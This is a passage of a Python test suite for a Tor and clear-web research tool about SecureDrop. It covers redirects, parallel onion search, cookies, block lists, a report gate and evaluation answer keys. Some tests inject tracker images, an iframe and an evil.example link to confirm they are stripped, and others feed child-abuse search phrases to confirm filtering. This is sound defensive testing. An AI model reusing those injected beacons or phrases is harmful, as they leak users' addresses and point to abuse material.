REAL = 'http://sdolvtfhatvsysc6l34d65ymdwxcujausv7k5jk4cy5ttzhjoi6fzvyd.onion/'
def redir(url, t): return (WEB_PAGE, 'text/html', len(WEB_PAGE), REAL if '/out/' in url else url)
sr = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide1', chat=FakeQwen(), fetcher=redir, engines=ENG_ALL); sr.round = 1
got = sr.load(dict(url='http://2fd6cemt4gmccflhm6imvdfvli3nf7zn6rfrwpsy7uhxrgbypvwf5fad.onion/out/eyJA', title='t', snippet='', kind='onion', label='', engine='excavator', marked=False))
check('scout: follows an engine redirect and records the real address', got and got[0]['url'] == REAL and any(e['kind'] == 'redirected' for e in sr.events), got and got[0]['url'])
sr.blocked_hosts.add('blockedsite.example')
got = (lambda: sr.load(dict(url='http://2fd6cemt4gmccflhm6imvdfvli3nf7zn6rfrwpsy7uhxrgbypvwf5fad.onion/out/X2', title='t', snippet='', kind='onion', label='', engine='excavator', marked=False)))
sr.fetch_raw = lambda u, t: (WEB_PAGE, 'text/html', len(WEB_PAGE), 'http://blockedsite.example/')
check('scout: a redirect to a blocked site is refused', got() is None)
# parallel engine search: all onion engines at once, results merged in engine order
import time as _time, threading as _th
PFX = {'juhanurmih': None, 'vormweb.de': (FX / 'vormweb-results.html').read_text(), 'tor66sewe': FXP['tor66'],
       '3bbad7fau': FXP['onionland'], '2fd6cemt4': FXP['excavator'], 'danexio62': DANEX_FX, 'torgolnpe': TORGOL_FX, 'securedrop.org': SD_API_FX}
AH_HOME, AH_RES = (FX / 'ahmia-home.html').read_text(), (FX / 'ahmia-results.html').read_text()
live = {'now': 0, 'max': 0}; lk = _th.Lock(); sizes = []
def slow_fetch(url, timeout):
    with lk: live['now'] += 1; live['max'] = max(live['max'], live['now'])
    _time.sleep(0.4)
    with lk: live['now'] -= 1
    if 'juhanurmih' in url: page = AH_RES if '/search/' in url else AH_HOME
    else: page = next(v for k, v in PFX.items() if k in url)
    with lk: sizes.append(len(page))
    return page, 'text/html', len(page)
ENG_ALL['securedrop']._static_cache = None
sp_ = S.Scout({'question': 'q', 'profile': 'deep', 'network': 'tor'}, tmp / 'par1', chat=FakeQwen(), fetcher=slow_fetch, engines=ENG_ALL); sp_.round = 1
t0 = _time.monotonic(); res = sp_.search('onion', 'securedrop'); took = _time.monotonic() - t0
order = [s_['engine'] for s_ in sp_.searches]
check('parallel: 8 onion engines searched at the same time (9 fetches x 0.4 s would take 3.6 s one by one)', took < 1.3 and live['max'] >= 5, (round(took, 2), live))
check('parallel: searches logged and merged in engine order, not arrival order', order == [n for n, e in ENG_ALL.items() if e.kind == 'onion'] and res and res[0]['engine'] == order[0], order)
check('parallel: every engine returned results', all(s_['n'] > 0 and s_['error'] is None for s_ in sp_.searches), [(s_['engine'], s_['n'], s_['error']) for s_ in sp_.searches])
check('parallel: byte counter adds up across threads', sp_.bytes == sum(sizes) and len(sizes) == 9, (sp_.bytes, sum(sizes), len(sizes)))
def fail_one(url, timeout):
    if 'tor66sewe' in url: raise OSError('engine down')
    return slow_fetch(url, timeout)
sp2 = S.Scout({'question': 'q', 'profile': 'deep', 'network': 'tor'}, tmp / 'par2', chat=FakeQwen(), fetcher=fail_one, engines=ENG_ALL); sp2.round = 1
r2 = sp2.search('onion', 'securedrop')
check('parallel: one engine failing does not stop the others', r2 and [s_['engine'] for s_ in sp2.searches if s_['error']] == ['tor66'], [(s_['engine'], s_['error']) for s_ in sp2.searches])

# Ahmia: results not seen alive within max_age_days (7) are dropped
_ah = (FX / 'ahmia-results.html').read_text(); _ahh = (FX / 'ahmia-home.html').read_text()
def _ahf(u): return _ah if 'search' in u else _ahh
E.NOW = calendar.timegm((2026, 12, 19, 0, 0, 0)); fresh = ENG_ALL['ahmia'].search(_ahf, 'x')
E.NOW = calendar.timegm((2027, 2, 1, 0, 0, 0)); stale = ENG_ALL['ahmia'].search(_ahf, 'x')
E.NOW = calendar.timegm((2026, 12, 2, 0, 0, 0)); allr = ENG_ALL['ahmia'].search(_ahf, 'x')
check('ahmia: results last seen over 7 days ago are dropped', (len(allr), len(fresh), len(stale)) == (3, 1, 0), (len(allr), len(fresh), len(stale)))
check('ahmia: last-seen dates parsed (and junk ignored)', ENG_ALL['ahmia'].mod.when('Dec. 16, 2026, 1:33 p.m.') == calendar.timegm((2026, 12, 16, 0, 0, 0)) and ENG_ALL['ahmia'].mod.when('soon') is None)

# prefetch: pages download in parallel ahead of reading; timing split model vs network
import time as _t2
def slow_pages(url, timeout):
    _t2.sleep(0.3); return scout_fetch(url, timeout)
spf = S.Scout({'question': 'Which news organisations run SecureDrop onion services?', 'profile': 'short', 'network': 'tor'}, tmp / 'pf1', chat=FakeQwen(), fetcher=slow_pages, engines=ENG)
spf.round = 1
cands = [dict(url=f'https://securedrop.org/p{i}', title='t', snippet='', kind='web', label='', engine='x', marked=False) for i in range(3)]
t0 = _t2.monotonic(); spf.prefetch([c['url'] for c in cands]); got = [spf.load(c) for c in cands]; took = _t2.monotonic() - t0
check('prefetch: 3 pages downloaded in parallel (0.3 s each, about 0.3 s total instead of 0.9 s)', took < 0.75 and all(got), round(took, 2))
check('prefetch: waiting time is counted as network time', spf.timing['net_wait_s'] > 0.2, spf.timing)
spf.write('# r', 'complete'); rj = json.loads((tmp / 'pf1' / 'run.json').read_text())
check('run.json: timing (model / network / other) and extras status recorded', set(rj['timing']) == {'model_s', 'net_wait_s', 'other_s'} and rj['extras'] == {'extras': 'not imported'}, (rj['timing'], rj['extras']))

# reranker and cleaner hooks (fake objects: the real ones run only inside the scout VM)
class FakeRR:
    def score(self, q, texts): return [10.0 if 'best' in t else 9.0 if 'good' in t else 0.0 for t in texts]
class FakeExtras:
    rr = FakeRR(); status = {'extras': 'fake'}; trafilatura = True
    def clean(self, html, url=None): return 'MAIN TEXT ' + 'Sources should use Tor Browser to reach the SecureDrop instance. ' * 6
sx = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'rr1', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG, extras=FakeExtras())
cs = [dict(url=f'https://a.example/{i}', title=f'title {i}', snippet='best' if i == 3 else 'meh', kind='web', label='', engine='x', marked=False) for i in range(5)]
check('rerank: the model score decides the order', sx.order('q', cs)[0]['url'] == 'https://a.example/3')
cs[3]['marked'] = True; cs[1]['snippet'] = 'good'
check('rerank: a "warning" label still pulls a result down (10 - 2 < 9)', sx.order('q', cs)[0]['url'] == 'https://a.example/1')
sx.round = 1; pg = sx.load(dict(url='https://securedrop.org/directory/', title='t', snippet='', kind='web', label='', engine='x', marked=False))
check('cleaner: the main text replaces the full page text when it is long enough', pg and pg[1].startswith('MAIN TEXT') and sx.cleaned == 1)
class BadRR:
    def score(self, q, t): raise RuntimeError('boom')
class BadExtras(FakeExtras): rr = BadRR()
sb = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'rr2', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG, extras=BadExtras())
check('rerank: a failing reranker falls back to word overlap (logged)', len(sb.order('q', cs)) == 5 and any(e['kind'] == 'rerank_failed' for e in sb.events))

# cookies: only for engines that opt in, only on their own host
import urllib.request as _ur
ck = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide5', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG_ALL).cookies
pol = ck._policy
def ok_for(url): return not pol.is_not_allowed(_ur.urlparse(url).hostname)
check('cookies: kept only for Excavator (opted in), on its own host', ok_for('http://2fd6cemt4gmccflhm6imvdfvli3nf7zn6rfrwpsy7uhxrgbypvwf5fad.onion/out/x') and not ok_for('http://tor66sewebgixwhcqfnp5inzp5x5uohhdy3kvtnyfxc2e5mxiuh34iid.onion/') and not ok_for('https://securedrop.org/'))
ck2 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide6', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG).cookies._policy
check('cookies: none at all when no engine opts in', ck2.is_not_allowed('securedrop.org') and ck2.is_not_allowed('2fd6cemt4gmccflhm6imvdfvli3nf7zn6rfrwpsy7uhxrgbypvwf5fad.onion'))
# Aman's block-list hook (blocklist.txt): tested with a harmless made-up word
bl = tmp / 'bl.txt'; bl.write_text('# comment\n\n[testcat] forbiddenwordxyz\nplainpattern42\n')
rules = S.load_blocklist(bl)
check('blocklist: loads patterns with and without a [category]', [c for c, _ in rules] == ['testcat', 'custom'], rules)
bl.write_text('[bad] (unclosed\n')
try: S.load_blocklist(bl); bad = 'loaded'
except ValueError as e: bad = str(e)
check('blocklist: an invalid line stops the run (fail closed)', 'line 1' in bad, bad)
check('blocklist: the shipped file is empty (Aman fills it in) and loads', S.load_blocklist(SRC / 'blocklist.txt') == [])
saved = S.BLOCKLIST; S.BLOCKLIST = rules
try:
    check('blocklist: blocked() names the category; the fixed child-abuse list still comes first', S.blocked('a forbiddenwordxyz b') == 'testcat' and S.blocked('pthc forbiddenwordxyz') == 'child-abuse' and S.blocked('securedrop') is None)
    sb_ = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide2', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG); sb_.round = 1
    check('blocklist: a matching query is never sent', sb_.search('onion', 'forbiddenwordxyz news') == [] and sb_.blocked_counts == {'testcat': 1} and not sb_.searches)
    BAD_SX = json.dumps({'results': [{'title': 'ok result', 'url': 'https://a.example/', 'content': 'fine'}, {'title': 'x', 'url': 'https://b.example/', 'content': 'plainpattern42 here'}]})
    sb2 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'wide3', chat=FakeQwen(), fetcher=lambda u, t: (BAD_SX, 'application/json', len(BAD_SX)), engines=ENG); sb2.round = 1
    rr = sb2.search('web', 'anything')
    check('blocklist: matching results are dropped before the model sees them', [x['url'] for x in rr] == ['https://a.example/'] and sb2.blocked_counts == {'custom': 1}, rr)
    BADP = WEB_PAGE.replace('Sources should use Tor Browser.', 'Sources should use Tor Browser. forbiddenwordxyz')
    sb3 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'wide4', chat=FakeQwen(), fetcher=lambda u, t: (BADP, 'text/html', len(BADP)), engines=ENG); sb3.round = 1
    check('blocklist: a matching page is dropped unread and its site blocked', sb3.load(dict(url='https://c.example/p', title='t', snippet='', kind='web', label='', engine='x', marked=False)) is None and 'c.example' in sb3.blocked_hosts)
    gb = tmp / 'wide-gate'; shutil.copytree(out, gb)
    (gb / 'dossier.jsonl').write_text(json.dumps(dict(notes[0], claim='about forbiddenwordxyz')) + '\n')
    rg = Gt.gate(gb, tmp / 'wide-gate-clean')
    check('blocklist: the host gate applies it to notes too', rg['notes'] == 0 and any('block-list (testcat)' in r_['why'] for r_ in rg['refused']), rg['refused'])
finally:
    S.BLOCKLIST = saved

# ------------------------------------------------------------------ audit 2026-12-19
leak = tmp / 'leak'; shutil.copytree(out, leak)
ln = dict(notes[0], claim='Fact ![x](http://tracker.example/p.png) <img src=http://tracker.example/i>', quote=notes[0]['quote'])
(leak / 'dossier.jsonl').write_text(json.dumps(ln) + '\n' + json.dumps(dict(notes[0], id=2, claim='buy child porn here')) + '\n')
(leak / 'report.md').write_text('See [n1] ![p](http://tracker.example/r.png) <iframe src="http://x.example"></iframe> [c](http://evil.example)\n[ref]: http://tracker.example/ref.png\n')
rl = Gt.gate(leak, tmp / 'leak-clean'); gmd = (tmp / 'gate.md').read_text(); crep = (tmp / 'leak-clean' / 'report.md').read_text()
import re as _re
def live(md): return _re.search(r'(?<!\\)!\[|<img|<iframe|(?<!\\)\]\(http|^\[ref\]:', md, _re.M)
check('audit: no remote image, HTML or live link survives into gate.md (real-IP leak in Markdown previewers)', not live(gmd), [l for l in gmd.splitlines() if 'tracker' in l or 'iframe' in l])
check('audit: same for the clean report the builder and Aman read', not live(crep), crep)
check('audit: citations still readable after escaping', '[n1]' in crep)
check('audit: the gate applies the content stop-list itself (scout VM is untrusted)', any(r['why'].startswith('block-list (child-abuse)') for r in rl['refused']) and rl['notes'] == 1, rl['refused'])
# Tor: clear-web http is upgraded, https->http redirects refused
seen = []
def rec(url, t):
    seen.append(url); return WEB_PAGE, 'text/html', len(WEB_PAGE)
st_ = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'audit1', chat=FakeQwen(), fetcher=rec, engines=ENG); st_.round = 1
st_.load(dict(url='http://plain.example.org/a', title='t', snippet='', kind='web', label='', engine='x', marked=False))
check('audit: in Tor mode clear-web http is fetched as https first', seen == ['https://plain.example.org/a'], seen)
sw = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'audit2', chat=FakeQwen(), fetcher=rec, engines=ENG); sw.round = 1; seen.clear()
sw.load(dict(url='http://plain.example.org/b', title='t', snippet='', kind='web', label='', engine='x', marked=False))
check('audit: WARP mode leaves http as it is', seen == ['http://plain.example.org/b'], seen)
import urllib.request as _u, urllib.error as _ue
nd = S.NoDowngrade()
try: nd.redirect_request(_u.Request('https://a.example/'), None, 302, 'Found', {}, 'http://a.example/'); down = 'allowed'
except _ue.HTTPError: down = 'refused'
check('audit: https -> http redirect refused', down == 'refused')
check('audit: https -> https redirect still followed', nd.redirect_request(_u.Request('https://a.example/'), None, 302, 'Found', {}, 'https://b.example/') is not None)
# a killed research run still stops and removes its VM
os.environ['CACHY_RESEARCH_JOBS'] = str(tmp / 'jobs'); os.environ['DEEPSCOUT_DEPS'] = str(tmp / 'no-deps')
import importlib.util as _iu, signal as _sig
_spec = _iu.spec_from_file_location('research_t', SRC / 'research.py'); R = _iu.module_from_spec(_spec); _spec.loader.exec_module(R)
calls, vm = [], {'scout-killed': None}
def fake_cachy(*args, timeout=600, check=True):
    calls.append(args[0])
    if args[0] == 'create': vm['scout-killed'] = 'stopped'
    if args[0] == 'start': vm['scout-killed'] = 'running'
    if args[0] == 'stop': vm['scout-killed'] = 'stopped'
    if args[0] == 'destroy': vm['scout-killed'] = None
    if args[0] == 'exec': os.kill(os.getpid(), _sig.SIGTERM)      # like `kill PID` during the scout run
    return R.sp.CompletedProcess(args, 0, '', '')
R.cachy = fake_cachy; R.qwen_up = lambda: True; R.verify_engine = lambda port=8095: (True, ''); R.state = lambda n: 'running' if n == 'searxng' else vm.get(n)
old_handlers = {sg: _sig.getsignal(sg) for sg in (_sig.SIGTERM, _sig.SIGHUP, _sig.SIGINT)}
rc = R.main(['run', 'killed', 'Which outlets run SecureDrop?'])
for sg, h in old_handlers.items(): _sig.signal(sg, h)
check('audit: SIGTERM during a run stops and destroys the scout VM (was left running with network)', rc == 130 and 'stop' in calls and calls[-1] == 'destroy' and vm['scout-killed'] is None, (rc, calls))

# extras staging: every file checked against deps.lock; a mismatch stops the run
import hashlib as _hl
dd = tmp / 'deps-ok'; (dd / 'wheels').mkdir(parents=True); (dd / 'models' / 'minilm-l6').mkdir(parents=True); (dd / 'models' / 'bge-m3').mkdir(parents=True)
for rel, body in (('wheels/a-1.0-py3-none-any.whl', b'wheel'), ('models/minilm-l6/model_int8.onnx', b'onnx'), ('models/bge-m3/model_int8.onnx', b'big')):
    (dd / rel).write_bytes(body)
lock = tmp / 'deps.lock'; lock.write_text('# test\n' + ''.join(f'{_hl.sha256((dd / r).read_bytes()).hexdigest()}  {r}\n' for r in ('wheels/a-1.0-py3-none-any.whl', 'models/minilm-l6/model_int8.onnx', 'models/bge-m3/model_int8.onnx')))
R.DEPS, R.DEPS_LOCK = dd, lock
st1 = tmp / 'stage1'; st1.mkdir(); msg = R.stage_extras(st1)
check('extras: hash-checked wheels and the small model are staged; the big model is not', msg.startswith('on (2 files') and (st1 / 'deps/wheels/a-1.0-py3-none-any.whl').exists() and not (st1 / 'deps/models/bge-m3').exists(), msg)
(dd / 'wheels/a-1.0-py3-none-any.whl').write_bytes(b'tampered')
try: R.stage_extras(tmp / 'stage2'); bad = 'staged'
except R.ResearchError as e: bad = str(e)
check('extras: a file that does not match deps.lock stops the run', 'does not match deps.lock' in bad, bad)
R.DEPS = tmp / 'nowhere'
check('extras: no deps folder means no extras (said so, run continues)', R.stage_extras(tmp / 'stage3').startswith('off'))

# gate: source tags, cross-checks between sites, report check
mk = lambda i, c, q, u, lab='': dict(id=i, claim=c, quote=q, title='t', url=u, label=lab)
gn = [mk(1, 'The Guardian runs a SecureDrop instance for sources', 'The Guardian SecureDrop lets sources share documents', 'https://www.theguardian.com/securedrop'),
      mk(2, 'ProPublica runs a SecureDrop instance for sources', 'ProPublica SecureDrop', 'https://www.propublica.org/securedrop'),
      mk(3, 'The Guardian operates a SecureDrop instance for anonymous sources', 'Guardian SecureDrop page', 'https://securedrop.org/directory/'),
      mk(4, 'Amnesty offers an onion service', 'our onion service', 'http://abcdefghijklmnop.onion/', 'verified')]
check('gate: source tags (outlet, project, onion verified, blog, official, unknown)',
      [Gt.source_tag(n['url'], n['label']) for n in gn] == ['outlet', 'outlet', 'project', 'onion, verified'] and Gt.source_tag('https://x.medium.com/a') == 'blog/forum'
      and Gt.source_tag('https://mha.gov.in/') == 'official' and Gt.source_tag('https://example.com/') == 'unknown')
cc = Gt.cross_check(gn)
check('gate: the same fact on 2 sites is confirmed; a different outlet with the same wording is not', cc[1] == ['securedrop.org'] and cc[3] == ['www.theguardian.com'] and cc[2] == [] and cc[4] == [], cc)
same_site = [gn[0], dict(gn[2], url='https://www.theguardian.com/other')]
check('gate: two notes from the same site do not confirm each other', Gt.cross_check(same_site) == {1: [], 3: []})
rc_ = Gt.report_check('# R\n\nThe Guardian runs SecureDrop [n1]. Amnesty International runs the BBC onion site since 2019 [n4].\nOutlets like Reuters use it too.\nok.', gn, 'Which news organizations run SecureDrop?')
check('gate: report check flags names/numbers missing from the cited notes, and uncited facts',
      [i['why'] for i in rc_] == ['not in the cited notes', 'no citation'] and rc_[0]['terms'] == ['2019', 'BBC', 'International'], rc_)
gg = tmp / 'gate-v2'; shutil.copytree(out, gg)
rg = Gt.gate(gg, tmp / 'gate-v2-clean'); md = (tmp / 'gate.md').read_text() if (tmp / 'gate.md').exists() else (gg.parent / 'gate.md').read_text()
check('gate: gate.json has tags, cross-checks and the report check; gate.md shows them', {'source_tags', 'confirmed_by', 'multi_source_notes', 'report_check'} <= set(rg) and 'Facts confirmed by 2+ sites' in md and '(single source)' in md, sorted(rg))

# answer keys and scorer
_ss = _iu.spec_from_file_location('score_t', SRC / 'eval' / 'score.py'); SC = _iu.module_from_spec(_ss); _ss.loader.exec_module(SC)
check('answer keys: one entry per test question, every fact has keywords', sorted(k for k in SC.KEYS if k.startswith('q')) == [f'q{i:02d}' for i in range(1, len(SC.QUESTIONS) + 1)] and all(f['any'] for k, v in SC.KEYS.items() if k.startswith('q') for f in v))
check('scorer: short keywords match whole words only; long ones match word starts', SC.hit('DW', 'the dw site') and not SC.hit('DW', 'they dwell') and SC.hit('censor', 'censorship in iran') and not SC.hit('Tor', 'a torrent site'))
f_, t_, _ = SC.score('q01', [{'claim': 'The Guardian runs SecureDrop, listed in the directory', 'quote': 'Freedom of the Press Foundation'}])
check('scorer: counts the facts covered by the notes', (f_, t_) == (3, 4), (f_, t_))

# ------------------------------------------------------------------ search-engine upgrades (2026-12-19)
# 1. minidom inline boundary spacing
md_sp = minidom.parse('<p><a href="/a">Guardian SecureDrop page</a><a href="/b">About us</a>, read <b>more</b>.</p>')
check('minidom: keeps space between adjacent inline tags without breaking punctuation',
      md_sp.text() == 'Guardian SecureDrop page About us, read more.', md_sp.text())

# 2. SearXNG params validation & passthrough
seen_sx = []
ENG_ALL['searxng'].search(lambda u: seen_sx.append(u) or SX, 'press freedom',
                          params={'categories': 'news', 'language': 'en', 'pageno': 2, 'time_range': 'year', 'evil': '1'})
check('engines: SearXNG forwards allowed params only (categories, language, pageno, time_range)',
      seen_sx and 'categories=news' in seen_sx[0] and 'language=en' in seen_sx[0] and 'pageno=2' in seen_sx[0]
      and 'time_range=year' in seen_sx[0] and 'evil=' not in seen_sx[0], seen_sx)
seen_vw = []
ENG_ALL['vormweb'].search(lambda u: seen_vw.append(u) or pages['vorm'], 'securedrop', params={'categories': 'news', 'pageno': 2})
check('engines: engines without supports_params ignore optional params',
      seen_vw and 'categories=' not in seen_vw[0] and 'pageno=' not in seen_vw[0], seen_vw)
check('engines: refuses unknown supports_params entry',
      'supports_params' in (bad_engine('x', good_toml + 'supports_params = ["api_key"]\n') or ''))

# 3. Tor66 snippet extraction (without bleeding into next result)
t66_html = ('<div><b><a href="http://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.onion/">Alpha</a></b>'
            ' Alpha info http://aaaa.onion/ Independent whistleblower news service for journalists.<br>'
            '<b><a href="http://bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb.onion/">Beta</a></b>'
            ' Beta info http://bbbb.onion/ Privacy email documentation mirror page.</div>')
t66_res = ENG_ALL['tor66'].search(lambda u: t66_html, 'test')
check('tor66: extracts snippet without bleeding into next result',
      len(t66_res) == 2 and 'whistleblower' in t66_res[0]['snippet'] and 'Privacy email' not in t66_res[0]['snippet']
      and 'Privacy email' in t66_res[1]['snippet'], t66_res)

# 4. first_json handles trailing braces / extra prose objects
check('json: first_json ignores trailing extra braces and later text',
      S.first_json('Note: {"a": 1, "b": "x"} see also {broken') == {'a': 1, 'b': 'x'})

# 5. Live FTS5 passage retrieval finds facts buried past PAGE_CHARS (12,000)
long_filler = ('Unrelated boilerplate paragraph about gardening and weather patterns in autumn. ' * 250)
secret_fact = 'The official SecureDrop release signing key uses RSA and publishes SHA-256 checksums for verification.'
LONG_HTML = f'<html><head><title>Long Doc</title></head><body><p>{long_filler}</p><p>{secret_fact}</p></body></html>'
seen_prompts = []
def long_chat(msgs, max_tokens):
    seen_prompts.append(msgs[-1]['content'])
    if 'Write exactly' in msgs[-1]['content']:
        return json.dumps({'queries': [{'kind': 'web', 'q': 'securedrop signing key'}]}), 10, 10
    if 'Pick up to' in msgs[-1]['content']:
        return json.dumps({'read': [0]}), 10, 10
    if 'Summarise what this page' in msgs[-1]['content']:
        return json.dumps({'relevant': True, 'summary': 'ok', 'notes': [{'claim': 'SecureDrop uses SHA-256 checksums', 'quote': secret_fact}]}), 10, 10
    if 'Check each claim' in msgs[-1]['content']:
        return json.dumps({'supported': [0]}), 10, 10
    return json.dumps({'report': 'Verified [n1].'}), 10, 10
sc_long = S.Scout({'question': 'How does SecureDrop verify its release signing key?', 'profile': 'plain', 'network': 'warp'},
                  tmp / 'run-fts', chat=long_chat,
                  fetcher=lambda u, t: (json.dumps({'results': [{'title': 'Long Doc', 'url': 'https://securedrop.org/long', 'content': 'key'}]}), 'application/json', 80) if 'searxng' in u else (LONG_HTML, 'text/html', len(LONG_HTML)),
                  engines={'searxng': ENG_ALL['searxng']})
sc_long.run()
check('fts5: buried fact past 12,000 chars is retrieved and cited',
      len(sc_long.notes) == 1 and any(e['kind'] == 'passages_selected' for e in sc_long.events)
      and any('SHA-256 checksums' in p for p in seen_prompts if 'Summarise what this page' in p), sc_long.events)

# 6. Adaptive web/onion budget rollover (dead onion sites don't starve web pages)
WEB4 = json.dumps({'results': [
    {'title': f'Web Page {i}', 'url': f'https://site{i}.org/p', 'content': f'Unique topic {i} fact'} for i in range(4)]})
PAGE_TOPICS = [
    'Amnesty International publishes documentation about internet censorship monitoring and circumvention tooling across multiple regions worldwide.',
    'Reporters Without Borders advocates for legal source protection statutes and confidential digital dropboxes for investigative newsrooms.',
    'Citizen Lab researchers analyze commercial spyware forensics, indicator extraction methods, and mobile verification workflows for journalists.',
    'Freedom of the Press Foundation maintains open-source submission systems, signing keys, and cryptographic verification guides for media outlets.',
]
def rollover_fetch(url, timeout):
    if url.startswith('http://searxng.cachy/'): return WEB4, 'application/json', len(WEB4)
    if 'juhanurmi' in url or 'vormweb' in url:
        t = pages['ahmia'] if 'search/?q=' in url else (pages['ahmia-home'] if 'juhanurmi' in url else pages['vorm'])
        return t, 'text/html', len(t)
    if url.startswith('https://site'):
        idx = int(url.split('site')[1][0])
        body = f'<html><head><title>Page {idx}</title></head><body><p>{PAGE_TOPICS[idx]} Additional detail paragraph number {idx} with distinct wording and verifiable facts about publication dates and technical architecture.</p></body></html>'
        return body, 'text/html', len(body)
    raise OSError('onion offline')
sc_roll = S.Scout({'question': 'journalism onion verification', 'profile': 'short', 'network': 'tor'},
                  tmp / 'run-roll', chat=FakeQwen(), fetcher=rollover_fetch, engines=ENG)
sc_roll.run()
check('budget: unused dead-onion slots roll over to web pages (4/4 live pages instead of 2/4)',
      len(sc_roll.pages) == 4 and any(e['kind'] == 'budget_rolled_over' for e in sc_roll.events),
      (len(sc_roll.pages), sc_roll.events))

# 7. SimHash mirror/clone collapse & Onion-Location capture & full-page blocked()
t_a = ' '.join(f'Sentence {i} discusses investigative journalism standards, cryptographic verification of onion services, metadata minimization, whistleblower protections, and independent archival practices.' for i in range(25))
t_b = t_a + ' Minor footer difference.'
check('simhash: near-duplicate pages have tiny Hamming distance',
      S.hamming(S.simhash64(t_a), S.simhash64(t_b)) <= 6, S.hamming(S.simhash64(t_a), S.simhash64(t_b)))
check('onion-location: accepts valid v3 onion URL and rejects clear-web/v2',
      S.parse_onion_location('http://sdolvtfhatvsysc6l34d65ymdwxcujausv7k5jk4cy5ttzhjoi6fzvyd.onion/dir/') is not None
      and S.parse_onion_location('https://evil.example/') is None
      and S.parse_onion_location('http://short.onion/') is None)
sc_mir = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'run-mir', chat=FakeQwen(),
                 fetcher=lambda u, t: (f'<html><head><title>Mirror</title><meta http-equiv="onion-location" content="http://sdolvtfhatvsysc6l34d65ymdwxcujausv7k5jk4cy5ttzhjoi6fzvyd.onion/"></head><body><p>{t_a}</p></body></html>', 'text/html', 1500),
                 engines=ENG)
got1 = sc_mir.load({'url': 'https://a.org/1', 'title': 'A', 'kind': 'web', 'label': '', 'engine': 'searxng'})
got2 = sc_mir.load({'url': 'http://sdolvtfhatvsysc6l34d65ymdwxcujausv7k5jk4cy5ttzhjoi6fzvyd.onion/1', 'title': 'M', 'kind': 'onion', 'label': '', 'engine': 'ahmia'})
check('mirror: cloned page on another domain is skipped and onion-location is captured',
      got1 is not None and got1[0]['onion_location'].endswith('.onion/') and got2 is None and sc_mir.mirrors_skipped == 1,
      (bool(got1), bool(got2), sc_mir.mirrors_skipped))
# Full-page blocked() scan beyond 20,000 chars
sc_blk = S.Scout({'question': 'q', 'profile': 'plain', 'network': 'warp'}, tmp / 'run-blk', chat=FakeQwen(),
                 fetcher=lambda u, t: ('<html><body>' + ('safe text ' * 2500) + ' free child porn here</body></html>', 'text/html', 30000),
                 engines=ENG)
check('safety: blocked() scans past 20,000 chars of page body',
      sc_blk.load({'url': 'https://late.org/x', 'title': 'Late', 'kind': 'web', 'label': '', 'engine': 'searxng'}) is None
      and 'late.org' in sc_blk.blocked_hosts)

# 8. Multi-engine consensus boost & health check
ded = S.dedupe([{'url': 'https://same.org/a/', 'title': 'T', 'snippet': '', 'engine': 'ahmia', 'label': '', 'marked': False, 'kind': 'onion'},
                {'url': 'https://same.org/a', 'title': 'T', 'snippet': 'Good snippet', 'engine': 'tor66', 'label': '', 'marked': False, 'kind': 'onion'}])
check('consensus: duplicate URLs across engines merge snippet and boost consensus count',
      len(ded) == 1 and ded[0]['consensus'] == 2 and ded[0]['snippet'] == 'Good snippet', ded)
sc_hc = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor', 'health_check': True}, tmp / 'run-hc', chat=FakeQwen(),
                fetcher=lambda u, t: (_ for _ in ()).throw(OSError('down')) if 'vormweb' in u else scout_fetch(u, t),
                engines=ENG)
hc_res = sc_hc.check_engines()
check('health: failing engine is marked dead and skipped in searches',
      not hc_res['vormweb']['ok'] and 'vormweb' in sc_hc.dead_engines and hc_res['ahmia']['ok']
      and not sc_hc.search('onion', 'securedrop') or all(s['engine'] != 'vormweb' for s in sc_hc.searches), hc_res)

# 9. AgentScout find action + timing['model_s']
ag_find = A.AgentScout({'question': 'release key', 'profile': 'short', 'network': 'warp'}, tmp / 'agent-find',
                       chat=ScriptedAgent([
                           lambda o: json.dumps({'action': 'search', 'args': {'kind': 'web', 'q': 'long'}}),
                           lambda o: json.dumps({'action': 'open', 'args': {'id': 'R1'}}),
                           lambda o: json.dumps({'action': 'find', 'args': {'q': 'SHA-256 checksums', 'page': 'P1'}}),
                           lambda o: json.dumps({'action': 'finish', 'args': {}}),
                       ]),
                       fetcher=lambda u, t: (json.dumps({'results': [{'title': 'Long', 'url': 'https://securedrop.org/long', 'content': 'doc'}]}), 'application/json', 80) if 'searxng' in u else (LONG_HTML, 'text/html', len(LONG_HTML)),
                       engines={'searxng': ENG_ALL['searxng']})
ag_find.run()
check('agent: find action retrieves buried FTS5 passage and turn records model_s',
      any('SHA-256 checksums' in o for o in ag_find.chat.obs if 'Best passages' in o)
      and json.loads((tmp / 'agent-find' / 'run.json').read_text())['timing']['model_s'] >= 0.0)

# 10. Gate mirror check: identical page_sha256 on two domains does NOT count as cross-site confirmation
mir_notes = [dict(mk(1, 'The Guardian runs a SecureDrop service', 'runs SecureDrop', 'http://mirror1.onion/'), page_sha256='a' * 64),
             dict(mk(2, 'The Guardian runs a SecureDrop service', 'runs SecureDrop', 'http://mirror2.onion/'), page_sha256='a' * 64)]
check('gate: byte-identical mirrored onion pages do not confirm each other',
      Gt.cross_check(mir_notes) == {1: [], 2: []}, Gt.cross_check(mir_notes))

# 11. Wayback CDX archive fallback for Tor-blocked/dead clear-web pages (never for .onion)
wb_calls = []
def wb_fetch(u, t):
    wb_calls.append(u)
